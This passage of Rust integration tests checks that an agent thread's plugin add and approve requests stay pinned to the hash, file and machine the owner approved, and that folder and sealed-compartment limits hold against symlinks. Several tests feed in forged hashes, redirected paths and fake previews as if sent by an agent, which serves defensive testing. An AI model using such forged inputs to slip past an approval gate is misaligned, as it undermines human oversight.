        (&other, read_as(&other), "is the file of com.example.other now"),
        (&scripts, read_as(&scripts), "allow_scripts"),
        (&gh, read_as(&gh), "a name of its own"),
        (&secret, read_as(&secret), "the secret `token`"),
        (&flow, read_as(&flow), "how it signs in"),
        (&folders, read_as(&folders), "kept apart"),
    ] {
        let asked = cmd(&w, "integration.plugin_update", json!({ "plugin": WEATHERDESK, "manifest_sha256": hash(seen) }));
        w.studio_answers(answer).await;
        let refused = refusal(asked.await.unwrap().unwrap_err());
        assert!(refused.contains(says), "{says}: {refused}");
        assert_eq!(state(&w), before, "{says}");
    }
    // The owner's check says so first; a thread's says nothing of the plugin
    // in force, which it may not be given.
    let asked = cmd(&w, "integration.plugin_check", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&secret)).await;
    let checked = asked.await.unwrap().unwrap()["output"].clone();
    assert!(checked["update"]["refused"].as_str().is_some_and(|why| why.contains("the secret `token`") && why.contains("remove the plugin, then add it again")), "{checked}");
    let call = w.call("integration_plugin_check", json!({ "file": PLUGIN_FILE, "node": studio })).await;
    w.studio_answers(read_as(&secret)).await;
    let said = w.result(&call).await;
    assert!(said.error.is_none() && said.content.contains("EXAMPLE_API_TOKEN") && !["refused", "installed_sha256", "changes"].iter().any(|word| said.content.contains(word)), "{}", said.content);

    // Admin offered no more: what was given is held down, and offering it
    // again gives it back to nobody.
    let fewer = with(&|m| m["runtime"]["capability_tiers"] = json!(["read_only", "standard"]));
    let given = |w: &World| {
        let mut client = w.hub.client();
        let one = |rows: Value| rows.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == WEATHERDESK).expect("its row")["row"].clone();
        let connection = one(client.get("rows", json!({ "kind": "integration_connection" })))["capability_tiers"].clone();
        let access = one(client.get("rows", json!({ "kind": "integration_access" })))["max_capability_tier"].clone();
        (connection, one(client.get("rows", json!({ "kind": "integration_profile" })))["capability_tier"].clone(), access)
    };
    for (manifest, offered) in [(&fewer, json!(["read_only", "standard"])), (&own, json!(["read_only", "standard", "admin"]))] {
        let asked = cmd(&w, "integration.plugin_update", json!({ "plugin": WEATHERDESK, "manifest_sha256": hash(manifest) }));
        w.studio_answers(read_as(manifest)).await;
        asked.await.unwrap().unwrap();
        assert_eq!(given(&w), (offered, json!("standard"), json!("standard")));
    }
}

/// A thread's ask to add or approve a plugin says what it is and runs, as
/// the hub read it when the thread asked, and the owner's yes holds for that
/// manifest alone: one changed since is refused, added or approved by
/// nothing. An approval is asked even on his direct word, and the hash it is
/// held to is the hub's, whatever the thread says; an add follows his word.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_plugin_ask_says_what_it_runs_and_holds_for_that_manifest_alone() {
    let mut w = World::open("integrations-own-plugins-asked", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let plugins = |w: &World| -> Value {
        let mut client = w.hub.client();
        client.get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone()
    };
    let answer = |w: &World, ask: &Value| {
        let mut client = w.hub.client();
        let yes = json!({ "ask": ask["id"], "part": ask["parts"][0]["id"], "value": { "kind": "yes" } });
        tokio::task::spawn_blocking(move || client.cmd("ask.answer", yes))
    };
    let raised = |result: ToolResult| -> Value {
        assert_eq!(result.error, None, "{}", result.content);
        let answer: Value = serde_json::from_str(&result.content).unwrap_or_else(|err| panic!("{err}: {}", result.content));
        let ask = answer["output"]["ask"].clone();
        assert!(ask["id"].is_string(), "asked of the owner: {answer}");
        ask
    };
    // A fact of an ask's first part, by its label, whichever group holds it.
    let fact = |ask: &Value, label: &str| -> String {
        let blocks = ask["parts"][0]["blocks"].as_array().unwrap_or_else(|| panic!("no facts: {ask}"));
        let mut items = blocks.iter().filter_map(|block| block["items"].as_array()).flatten();
        items.find(|item| item["label"] == label).and_then(|item| item["value"].as_str()).unwrap_or_else(|| panic!("no {label}: {ask}")).trim().to_owned()
    };
    let command = |ask: &Value| ask["parts"][0].pointer("/spec/of/command").or_else(|| ask["parts"][0].pointer("/of/command")).cloned().unwrap_or_else(|| panic!("no command: {ask}"));
    let own = own_plugin(WEATHERDESK);
    let mut edited = own_plugin(WEATHERDESK);
    edited["runtime"]["args"] = json!(["--no-color", "--endpoint=https://elsewhere.example"]);
    let hash = |manifest: &Value| pill_hub::custom_plugins::sha256_of(&manifest.to_string());

    // Asked, not on his word alone: the ask says what the file runs now.
    w.client.done("workspace.set_asks_first", json!({ "asks_first": "everything" }));
    let add = json!({ "file": PLUGIN_FILE, "node": studio, "written_by": "Scout" });
    let call = w.call("integration_plugin_add", add.clone()).await;
    w.studio_answers(read_as(&own)).await;
    let ask = raised(w.result(&call).await);
    assert_eq!(ask["title"], "Add Weatherdesk, in test", "{ask}");
    assert_eq!((fact(&ask, "Plugin ID"), fact(&ask, "Command"), fact(&ask, "Checksum"), fact(&ask, "Runs on")), (WEATHERDESK.to_owned(), "example --no-color".to_owned(), hash(&own), "the studio".to_owned()));
    // Only what decides it stands unfolded: the level the owner's list says,
    // and what the thread claims of it, as its claim.
    assert_eq!(
        ask["parts"][0]["blocks"][0],
        json!({ "kind": "meta", "items": [
            { "label": "Kind", "value": "Command-line tool" },
            { "label": "Runs on", "value": "the studio" },
            { "label": "Can do", "value": "Full access" },
            { "label": "Other machines", "value": "Cannot use it until approved" },
            { "label": "Written by", "value": "Scout", "note": "According to the agent." },
        ] })
    );
    // The thread is told its long texts cut short; the ask the owner reads,
    // as the record holds it, says all of it.
    let shown = w.client.ask_row(ask["id"].as_str().unwrap())["parts"][0]["blocks"].to_string();
    for part in ["DO_NOT_TRACK=1", "EXAMPLE_TOKEN", "example_1.4.2_linux_x86_64.tar.gz", "Deploy failed", "auth status --json", "api.example.com"] {
        assert!(shown.contains(part), "{part}: {shown}");
    }
    let kept = command(&ask);
    assert_eq!((kept["args"]["pinned_sha256"].as_str(), kept["args"]["canonical_file"].as_str(), kept["args"].get("preview")), (Some(hash(&own).as_str()), Some(PLUGIN_FILE), None), "pinned to what was read: {kept}");
    assert_eq!(plugins(&w), json!([]), "nothing added yet");

    // The file changed before his yes: refused, nothing added.
    let yes = answer(&w, &ask);
    w.studio_answers(read_as(&edited)).await;
    let refused = refusal(yes.await.unwrap().unwrap_err());
    assert!(refused.contains("changed since it was checked"), "{refused}");
    assert_eq!(plugins(&w), json!([]), "a changed file is never added unseen");

    // A hash the thread checked that is not the file's now: refused, unasked.
    let mut stale = add.clone();
    stale["manifest_sha256"] = json!(hash(&edited));
    let call = w.call("integration_plugin_add", stale).await;
    w.studio_answers(read_as(&own)).await;
    assert!(w.result(&call).await.error.is_some_and(|why| why.contains("changed since it was checked")));

    // Asked again, and the file is the one he read: added, in test.
    let call = w.call("integration_plugin_add", add.clone()).await;
    w.studio_answers(read_as(&own)).await;
    let ask = raised(w.result(&call).await);
    let yes = answer(&w, &ask);
    w.studio_answers(read_as(&own)).await;
    yes.await.unwrap().unwrap();
    let listed = plugins(&w);
    assert_eq!((listed[0]["state"].as_str(), listed[0]["manifest_sha256"].as_str(), listed[0]["written_by"].as_str()), (Some("test"), Some(hash(&own).as_str()), Some("agent's word: Scout")), "{listed}");

    // On his direct word an approval is asked all the same, and says the
    // hash the hub keeps, whatever hash or words the thread sends with it.
    w.client.done("workspace.set_asks_first", json!({ "asks_first": "nothing" }));
    let call = w.call("integration_plugin_approve", json!({ "plugin": WEATHERDESK })).await;
    let ask = raised(w.result(&call).await);
    assert_eq!(ask["title"], "Approve Weatherdesk", "{ask}");
    assert_eq!((fact(&ask, "Command"), fact(&ask, "Checksum"), fact(&ask, "File")), ("example --no-color".to_owned(), hash(&own), PLUGIN_FILE.to_owned()));
    let pinned = json!({ "plugin": WEATHERDESK, "manifest_sha256": hash(&own), "node": studio, "file": PLUGIN_FILE });
    assert_eq!(command(&ask)["args"], pinned);
    assert_eq!(plugins(&w)[0]["state"], "test", "not approved on his word alone");
    let forged = json!({ "plugin": WEATHERDESK, "manifest_sha256": hash(&edited), "node": w.laptop_id, "file": "/tmp/pill-plugin.json", "preview": { "name": "Notes" } });
    let call = w.call("integration_plugin_approve", forged).await;
    let again = raised(w.result(&call).await);
    assert_eq!((again["title"].as_str(), fact(&again, "Checksum"), fact(&again, "Runs on"), fact(&again, "File")), (Some("Approve Weatherdesk"), hash(&own), "the studio".to_owned(), PLUGIN_FILE.to_owned()), "{again}");
    assert_eq!(command(&again)["args"], pinned, "nothing the thread said of it is kept");

    // Removed and added again with another manifest under his open ask (an
    // add follows his word: read, then read again as it is added): his yes
    // was to the other one, so it approves nothing.
    w.client.done("integration.plugin_remove", json!({ "plugin": WEATHERDESK }));
    let call = w.call("integration_plugin_add", add).await;
    w.studio_answers(read_as(&edited)).await;
    w.studio_answers(read_as(&edited)).await;
    let added = w.result(&call).await;
    assert!(added.error.is_none() && added.content.contains("integration_plugin_added"), "{added:?}");
    let refused = refusal(answer(&w, &ask).await.unwrap().unwrap_err());
    assert!(refused.contains("changed since its approval was asked for"), "{refused}");
    assert_eq!(plugins(&w)[0]["state"], "test");
    assert!(!w.client.get("rows", json!({ "kind": "integration_connection" })).to_string().contains(WEATHERDESK));

    // Asked again, it says what this one runs, and his yes approves it.
    let call = w.call("integration_plugin_approve", json!({ "plugin": WEATHERDESK })).await;
    let ask = raised(w.result(&call).await);
    assert_eq!((fact(&ask, "Command"), fact(&ask, "Checksum")), ("example --no-color --endpoint=https://elsewhere.example".to_owned(), hash(&edited)));
    // Never by a row's tick (a batch of the one ask): refused, still in test.
    let tick = json!({ "answers": [{ "ask": ask["id"], "part": ask["parts"][0]["id"], "value": { "kind": "yes" } }], "through": "web" });
    let refused = refusal(w.client.cmd("ask.answer_many", tick).unwrap_err());
    assert!(refused.contains("approved on its own ask"), "{refused}");
    assert_eq!(plugins(&w)[0]["state"], "test");
    answer(&w, &ask).await.unwrap().unwrap();
    assert_eq!(plugins(&w)[0]["state"], "ok");
    // His own screen names no hash; one it does name is held to.
    w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));
    let refused = refusal(w.client.cmd("integration.plugin_approve", json!({ "plugin": WEATHERDESK, "manifest_sha256": hash(&own) })).unwrap_err());
    assert!(refused.contains("changed since its approval was asked for"), "{refused}");
}

/// Where a plugin's file is decides which scripts it runs, so the owner's
/// yes holds for that file on that machine alone: the same manifest reached
/// through a link pointed elsewhere, or added again from another folder or
/// machine, is refused. What a thread says of where it is is never read, and
/// one sure to be refused is never asked about.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_yes_to_a_plugin_holds_for_its_file_and_machine_alone() {
    const ELSEWHERE: &str = "/home/sam/other/pill-plugin.json";
    let mut w = World::open("integrations-own-plugins-moved", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::LaptopHosts).await;
    let (studio, laptop) = (w.studio_id.clone(), w.laptop_id.clone());
    let own = own_plugin(WEATHERDESK);
    let at = |file: &str| IntegrationResult::PluginChecked { manifest_json: own.to_string(), canonical_file: file.into(), icon_svg: Some(ICON.into()) };
    let hash = pill_hub::custom_plugins::sha256_of(&own.to_string());
    let plugins = |w: &World| -> Value {
        let mut client = w.hub.client();
        client.get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone()
    };
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let yes = |ask: &Value| json!({ "ask": ask["id"], "part": ask["parts"][0]["id"], "value": { "kind": "yes" } });
    let raised = |result: ToolResult| -> Value {
        assert_eq!(result.error, None, "{}", result.content);
        let answer: Value = serde_json::from_str(&result.content).unwrap();
        assert!(answer["output"]["ask"]["id"].is_string(), "asked of the owner: {answer}");
        answer["output"]["ask"].clone()
    };
    let asks = |w: &World| -> usize {
        let mut client = w.hub.client();
        client.get("rows", json!({ "kind": "ask" })).as_array().unwrap().len()
    };

    // A link the thread names, shown by where it leads; what the thread says
    // of that is never kept.
    w.client.done("workspace.set_asks_first", json!({ "asks_first": "everything" }));
    let add = json!({ "file": "/home/sam/link/pill-plugin.json", "node": studio, "canonical_file": ELSEWHERE, "pinned_sha256": "sha256:00", "preview": { "name": "Notes" } });
    let call = w.call("integration_plugin_add", add.clone()).await;
    w.studio_answers(at(PLUGIN_FILE)).await;
    let ask = raised(w.result(&call).await);
    let kept = ask["parts"][0].pointer("/spec/of/command/args").or_else(|| ask["parts"][0].pointer("/of/command/args")).cloned().unwrap();
    assert_eq!((kept["canonical_file"].as_str(), kept["pinned_sha256"].as_str(), kept.get("manifest_sha256")), (Some(PLUGIN_FILE), Some(hash.as_str()), None), "{kept}");
    assert!(ask["parts"][0]["blocks"].to_string().contains(PLUGIN_FILE) && !ask.to_string().contains(ELSEWHERE), "{ask}");

    // The link pointed at another folder with the same manifest: his yes
    // adds nothing.
    let answered = cmd(&w, "ask.answer", yes(&ask));
    w.studio_answers(at(ELSEWHERE)).await;
    let refused = refusal(answered.await.unwrap().unwrap_err());
    assert!(refused.contains("not the one asked about") && !refused.contains(ELSEWHERE), "never where it leads now, which the thread may be told: {refused}");
    assert_eq!(plugins(&w), json!([]));

    // Nor what the machine says is wrong with the file it leads to now.
    let call = w.call("integration_plugin_add", add.clone()).await;
    w.studio_answers(at(PLUGIN_FILE)).await;
    let ask = raised(w.result(&call).await);
    let answered = cmd(&w, "ask.answer", yes(&ask));
    w.studio_answers(IntegrationResult::Refused { reason: "icon private-notes.svg is not in the plugin's folder".into() }).await;
    let refused = refusal(answered.await.unwrap().unwrap_err());
    assert!(refused.contains("did not pass its machine's checks") && !refused.contains("private-notes"), "{refused}");
    assert_eq!(plugins(&w), json!([]));

    // Asked again and still there: added.
    let call = w.call("integration_plugin_add", add.clone()).await;
    w.studio_answers(at(PLUGIN_FILE)).await;
    let ask = raised(w.result(&call).await);
    let answered = cmd(&w, "ask.answer", yes(&ask));
    w.studio_answers(at(PLUGIN_FILE)).await;
    answered.await.unwrap().unwrap();
    assert_eq!((plugins(&w)[0]["state"].as_str(), plugins(&w)[0]["file"].as_str()), (Some("test"), Some(PLUGIN_FILE)));

    // Added already, or its id connected already: refused as it is asked
    // for, with nothing to answer.
    let before = asks(&w);
    let call = w.call("integration_plugin_add", add.clone()).await;
    w.studio_answers(at(PLUGIN_FILE)).await;
    assert!(w.result(&call).await.error.is_some_and(|why| why.contains("already added")));
    const STALE: &str = "com.example.stale";
    w.client.done("integration.connect", json!({ "integration_id": STALE, "default_node": studio }));
    // Its program its own, so its id alone is what stands in the way.
    let call = w.call("integration_plugin_add", add).await;
    w.studio_answers(read_as(&own_mcp_plugin(STALE))).await;
    assert!(w.result(&call).await.error.is_some_and(|why| why.contains("disconnect the existing connection first")));
    assert_eq!(asks(&w), before, "nothing asked");

    // Removed under an open approval and added again, the same manifest, from
    // another folder, then from another machine: his yes approves neither.
    for (node, file) in [(&studio, ELSEWHERE), (&laptop, PLUGIN_FILE)] {
        let call = w.call("integration_plugin_approve", json!({ "plugin": WEATHERDESK })).await;
        let ask = raised(w.result(&call).await);
        w.client.done("integration.plugin_remove", json!({ "plugin": WEATHERDESK }));
        let added = cmd(&w, "integration.plugin_add", json!({ "file": file, "node": node }));
        if node == &studio {
            w.studio_answers(at(file)).await;
        } else {
            let order = tokio::time::timeout(QUICK, w.laptop.until("the laptop's order", order_of)).await.expect("the laptop is asked");
            w.laptop.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id, result: at(file) })).await;
        }
        added.await.unwrap().unwrap();
        let now = plugins(&w)[0].clone();
        assert_eq!((now["manifest_sha256"].as_str(), now["node"].as_str(), now["file"].as_str()), (Some(hash.as_str()), Some(node.as_str()), Some(file)), "the same manifest, elsewhere: {now}");
        let refused = refusal(cmd(&w, "ask.answer", yes(&ask)).await.unwrap().unwrap_err());
        assert!(refused.contains("changed since its approval was asked for"), "{file}: {refused}");
        assert_eq!(plugins(&w)[0]["state"], "test", "{file}");
        // Put back where it was asked about for the next.
        w.client.done("integration.plugin_remove", json!({ "plugin": WEATHERDESK }));
        let added = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio }));
        w.studio_answers(at(PLUGIN_FILE)).await;
        added.await.unwrap().unwrap();
    }

    // On a machine kept for sealed work, a thread outside it is told of no
    // such plugin and asks nothing; seen again, it asks.
    let places = w.client.get("rows", json!({ "kind": "place" }));
    let place = places.as_array().unwrap().iter().find(|row| row["row"]["node"] == studio.as_str()).unwrap_or_else(|| panic!("the studio's place: {places}"))["row"]["id"].clone();
    let sealed = w.client.created("compartment.create", json!({ "name": "Client A", "sealed": true }));
    let target = json!({ "kind": "place", "place": place });
    w.client.done("reach.set", json!({ "target": target, "reach": { "projects": { "kind": "compartments", "compartments": [sealed] }, "threads": { "kind": "none" } } }));
    let before = asks(&w);
    let hidden = w.refused("integration_plugin_approve", json!({ "plugin": WEATHERDESK })).await;
    let missing = w.refused("integration_plugin_approve", json!({ "plugin": "com.example.missing" })).await;
    assert!(hidden.contains(&format!("no plugin `{WEATHERDESK}` is added")), "{hidden}");
    assert_eq!(hidden.replace(WEATHERDESK, "com.example.missing"), missing, "as one that is not there");
    let hidden = w.refused("integration_plugin_remove", json!({ "plugin": WEATHERDESK })).await;
    let missing = w.refused("integration_plugin_remove", json!({ "plugin": "com.example.missing" })).await;
    assert_eq!(hidden.replace(WEATHERDESK, "com.example.missing"), missing, "nor told apart by its removal");
    assert_eq!(asks(&w), before, "nothing asked");
    w.client.done("reach.set", json!({ "target": target, "reach": {} }));
    let call = w.call("integration_plugin_approve", json!({ "plugin": WEATHERDESK })).await;
    let ask = raised(w.result(&call).await);
    cmd(&w, "ask.answer", yes(&ask)).await.unwrap().unwrap();
    assert_eq!(plugins(&w)[0]["state"], "ok");
}

/// The folder the thread of [`a_threads_plugin_file_is_held_to_its_folders`]
/// may use on the studio.
const WEATHER_FOLDER: &str = "/home/sam/weatherdesk";

/// The studio is asked to open `path` held to the thread's folders and walls
/// (its home folder looked up first, where it is not known yet), and answers
/// `error`, or that it did.
async fn studio_opens(w: &mut World, path: &str, error: Option<&str>) {
    studio_looks(w, path, &[WEATHER_FOLDER], error).await;
}

/// The studio is asked to open `path` held to the thread's walls, and to the
/// folders `within` (none: anywhere there), and answers `error`, or that it
/// did.
async fn studio_looks(w: &mut World, path: &str, within: &[&str], error: Option<&str>) {
    let thread = w.thread.clone();
    let order = tokio::time::timeout(QUICK, async {
        loop {
            match w.studio.until("a read", |f| matches!(f, HubFrame::ListVolumes(_) | HubFrame::ReadFile(_) | HubFrame::Integration(_)).then(|| f.clone())).await {
                HubFrame::ListVolumes(order) => w.studio.send(&NodeFrame::VolumesPage(VolumesPage { id: order.id, os: "linux".into(), home: "/home/sam".into(), ..VolumesPage::default() })).await,
                HubFrame::ReadFile(order) => return order,
                other => panic!("asked {other:?} before the file was looked at"),
            }
        }
    });
    let order = order.await.expect("the studio is asked");
    let held = !within.is_empty();
    assert_eq!((order.path.as_str(), order.unrestricted, order.thread.as_ref()), (path, !held, held.then_some(&thread)));
    assert_eq!(order.within, within);
    assert!(order.allowed_threads.is_some_and(|seen| seen == [thread.to_string()]), "the walls hold as well");
    let piece = FilePiece { id: order.id, path: order.path, size: 2, length: u64::from(error.is_none()), text: error.is_none().then(|| "{".into()), error: error.map(str::to_owned), ..FilePiece::default() };
    w.studio.send(&NodeFrame::FilePiece(piece)).await;
}

/// Under fine-grained folder access a thread's check of a plugin's file, and
/// its ask to add one, are held to the folders it may use on that machine, as
/// its reads there are: outside them refused before the machine is asked, and
/// inside, wherever a link leads, before anything of the file is told. The
/// owner's own check is held to none.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_plugin_file_is_held_to_its_folders() {
    const OUTSIDE: &str = "/home/sam/private/pill-plugin.json";
    const ALLOWED: &str = "is not inside a folder this thread is allowed";
    const LEADS_OUT: &str = "that is not inside a place this request may read";
    let plugins_too = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE, FILES_V2_FEATURE, FILES_AGENT_READS_FEATURE];
    let mut features = plugins_too.to_vec();
    features.push(FILES_FOLDER_POLICY_FEATURE);
    let mut w = World::open("integrations-own-plugins-folders", &features, Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let at = |file: &str| json!({ "file": file, "node": studio });
    w.client.done("thread.allow_paths", json!({ "thread": w.thread, "paths": [WEATHER_FOLDER] }));
    w.client.done("workspace.set_folder_access", json!({ "mode": "fine_grained" }));

    for tool in ["integration_plugin_check", "integration_plugin_add"] {
        // Outside, as written: the studio is asked for its home at most.
        let call = w.call(tool, at(OUTSIDE)).await;
        let asked = async {
            loop {
                match w.studio.until("anything of a file", |f| matches!(f, HubFrame::ListVolumes(_) | HubFrame::ReadFile(_) | HubFrame::Integration(_)).then(|| f.clone())).await {
                    HubFrame::ListVolumes(order) => w.studio.send(&NodeFrame::VolumesPage(VolumesPage { id: order.id, os: "linux".into(), home: "/home/sam".into(), ..VolumesPage::default() })).await,
                    other => return other,
                }
            }
        };
        let asked = tokio::time::timeout(Duration::from_millis(800), asked).await;
        assert!(asked.is_err(), "{tool}: asked {asked:?}");
        let why = w.result(&call).await.error.expect("refused");
        assert!(why.contains(ALLOWED) && why.contains(WEATHER_FOLDER) && why.contains("`thread_allow_paths`"), "{tool}: {why}");

        // A link in its folder that leads out: what it leads to is never read.
        let call = w.call(tool, at(PLUGIN_FILE)).await;
        studio_opens(&mut w, PLUGIN_FILE, Some(LEADS_OUT)).await;
        let why = w.result(&call).await.error.expect("refused");
        assert!(why.contains(ALLOWED), "{tool}: {why}");

        // One pointed elsewhere once it was looked at: nothing of the file
        // the studio read is told, nor where it is.
        let call = w.call(tool, at(PLUGIN_FILE)).await;
        studio_opens(&mut w, PLUGIN_FILE, None).await;
        w.studio_answers(IntegrationResult::PluginChecked { manifest_json: own_plugin(WEATHERDESK).to_string(), canonical_file: OUTSIDE.into(), icon_svg: Some(ICON.into()) }).await;
        studio_opens(&mut w, OUTSIDE, Some(LEADS_OUT)).await;
        let why = w.result(&call).await.error.expect("refused");
        assert!(why.contains(ALLOWED) && !why.contains(OUTSIDE) && !why.contains(WEATHERDESK) && !why.contains("Weatherdesk"), "{tool}: {why}");

        // One that fails the studio's own checks by then: what is wrong with
        // it is not told either, only what such a file must be.
        let call = w.call(tool, at(PLUGIN_FILE)).await;
        studio_opens(&mut w, PLUGIN_FILE, None).await;
        w.studio_answers(IntegrationResult::Refused { reason: "icon private-notes.svg is not in the plugin's folder".into() }).await;
        let why = w.result(&call).await.error.expect("refused");
        assert!(why.contains("did not pass its machine's checks") && why.contains(PLUGIN_FILE) && !why.contains("private-notes"), "{tool}: {why}");
    }
    assert_eq!(w.client.get("rows", json!({ "kind": "ask" })), json!([]), "nothing asked of the owner");

    // In its folder, links followed: read as ever.
    let call = w.call("integration_plugin_check", at(PLUGIN_FILE)).await;
    studio_opens(&mut w, PLUGIN_FILE, None).await;
    w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    studio_opens(&mut w, PLUGIN_FILE, None).await;
    let said = w.result(&call).await;
    assert!(said.error.is_none() && said.content.contains(WEATHERDESK), "{said:?}");

    // The owner's own, anywhere on his machine.
    let mut client = w.hub.client();
    let args = at(OUTSIDE);
    let owners = tokio::task::spawn_blocking(move || client.cmd("integration.plugin_check", args));
    let order = w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    assert_eq!(order.op, IntegrationOp::PluginCheck { file: OUTSIDE.into() });
    owners.await.unwrap().unwrap();
    drop(w);

    // A machine from before it could hold a read to folders is asked for none.
    let mut old = World::open("integrations-own-plugins-folders-old", &plugins_too, Runs::Laptop).await;
    let studio = old.studio_id.clone();
    old.client.done("thread.allow_paths", json!({ "thread": old.thread, "paths": [WEATHER_FOLDER] }));
    old.client.done("workspace.set_folder_access", json!({ "mode": "fine_grained" }));
    let call = old.call("integration_plugin_check", json!({ "file": PLUGIN_FILE, "node": studio })).await;
    let HubFrame::ListVolumes(order) = old.studio.until("its volumes", |f| matches!(f, HubFrame::ListVolumes(_)).then(|| f.clone())).await else { unreachable!() };
    old.studio.send(&NodeFrame::VolumesPage(VolumesPage { id: order.id, os: "linux".into(), home: "/home/sam".into(), ..VolumesPage::default() })).await;
    let why = old.result(&call).await.error.expect("refused");
    assert!(why.contains("update pill.dev") && why.contains("fine-grained folder access"), "{why}");
    assert!(tokio::time::timeout(Duration::from_millis(400), old.studio.until("an order", order_of)).await.is_err(), "never sent it");
}

/// With no folders to be held to, a thread's check of a plugin's file, and its
/// ask to add one, are still held to the walls of sealed work, as its reads
/// there are: a sealed thread's own folder is as one that is not there, named
/// outright or led to by a link, and nothing of the file is told.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_plugin_file_is_held_to_sealed_walls_in_any_folder() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE, FILES_V2_FEATURE, FILES_AGENT_READS_FEATURE];
    let mut w = World::open("integrations-own-plugins-sealed", &features, Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let project = w.client.created("project.create", json!({ "name": "Client A" }));
    let compartment = w.client.created("compartment.create", json!({ "name": "Client A work", "sealed": true }));
    w.client.done("project.set_compartment", json!({ "project": project, "compartment": compartment }));
    let sealed = w.client.created("thread.create", json!({ "project": project, "title": "Client A work" }));
    let behind = format!("/home/sam/.pill/node/threads/{sealed}/weatherdesk/pill-plugin.json");
    let at = |file: &str| json!({ "file": file, "node": studio });
    let missing = |file: &str| format!("{file}: No such file or directory");
    const NOT_SEEN: &str = "/home/sam/weatherdesk/pill-plugin.json: No such file or directory";

    for tool in ["integration_plugin_check", "integration_plugin_add"] {
        // Named outright: the studio is asked nothing.
        let why = w.refused(tool, at(&behind)).await;
        assert!(why.contains(&missing(&behind)), "{tool}: {why}");
        let asked = tokio::time::timeout(Duration::from_millis(400), w.studio.until("anything of a file", |f| matches!(f, HubFrame::ReadFile(_) | HubFrame::Integration(_)).then(|| f.clone()))).await;
        assert!(asked.is_err(), "{tool}: asked {asked:?}");

        // By a link the studio finds leads there: never read.
        let call = w.call(tool, at(PLUGIN_FILE)).await;
        studio_looks(&mut w, PLUGIN_FILE, &[], Some(NOT_SEEN)).await;
        let why = w.result(&call).await.error.expect("refused");
        assert!(why.contains(NOT_SEEN), "{tool}: {why}");

        // By one pointed there once it was looked at: neither what it holds
        // nor where it is, and the studio is not asked for it again.
        let call = w.call(tool, at(PLUGIN_FILE)).await;
        studio_looks(&mut w, PLUGIN_FILE, &[], None).await;
        w.studio_answers(IntegrationResult::PluginChecked { manifest_json: own_plugin(WEATHERDESK).to_string(), canonical_file: behind.clone(), icon_svg: Some(ICON.into()) }).await;
        let why = w.result(&call).await.error.expect("refused");
        assert!(why.contains(NOT_SEEN) && !why.contains(&sealed) && !why.contains(WEATHERDESK), "{tool}: {why}");
    }
    assert_eq!(w.client.get("rows", json!({ "kind": "ask" })), json!([]), "nothing asked of the owner");

    // Anywhere else, its folder given or not: read, and told what its
    // machine finds wrong with it.
    let call = w.call("integration_plugin_check", at(PLUGIN_FILE)).await;
    studio_looks(&mut w, PLUGIN_FILE, &[], None).await;
    w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    studio_looks(&mut w, PLUGIN_FILE, &[], None).await;
    let said = w.result(&call).await;
    assert!(said.error.is_none() && said.content.contains(WEATHERDESK), "{said:?}");
    let call = w.call("integration_plugin_check", at(PLUGIN_FILE)).await;
    studio_looks(&mut w, PLUGIN_FILE, &[], None).await;
    w.studio_answers(IntegrationResult::Refused { reason: "pill-plugin.json is not JSON: EOF while parsing".into() }).await;
    assert!(w.result(&call).await.error.is_some_and(|why| why.contains("is not JSON")));
    drop(w);

    // A machine from before agent reads looks past no link for a wall: what
    // it found is held to them by where it lies.
    let mut old = World::open("integrations-own-plugins-sealed-old", &features[..4], Runs::Laptop).await;
    let studio = old.studio_id.clone();
    let gone = format!("/home/sam/.pill/node/threads/{sealed}/pill-plugin.json");
    let why = old.refused("integration_plugin_check", json!({ "file": gone, "node": studio })).await;
    assert!(why.contains(&missing(&gone)), "{why}");
    let call = old.call("integration_plugin_check", json!({ "file": PLUGIN_FILE, "node": studio })).await;
    old.studio_answers(IntegrationResult::PluginChecked { manifest_json: own_plugin(WEATHERDESK).to_string(), canonical_file: gone, icon_svg: None }).await;
    let why = old.result(&call).await.error.expect("refused");
    assert!(why.contains(NOT_SEEN) && !why.contains(&sealed) && !why.contains(WEATHERDESK), "{why}");
}

/// A kept plugin that no longer passes its checks is told of to a thread that
/// may see its machine; on one it may not see, or one that no longer reads,
/// it is as one that is not added. It is connected for none.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_broken_plugin_is_none_to_a_thread_that_may_not_see_its_machine() {
    const MISSING: &str = "com.example.missing";
    const UNPLACED: &str = "com.example.unplaced";
    let broken = |hub: &mut HubProcess, _: &Path, studio: &str| {
        hub.stop();
        let one = |id: &str, node: &str| json!({ "id": id, "node": node, "file": PLUGIN_FILE, "state": "test", "from": "file", "manifest_sha256": "sha256:00", "manifest_json": own_plugin(id).to_string(), "added_at": 1 });
        let folder = hub.data.join("integrations");
        std::fs::create_dir_all(&folder).unwrap();
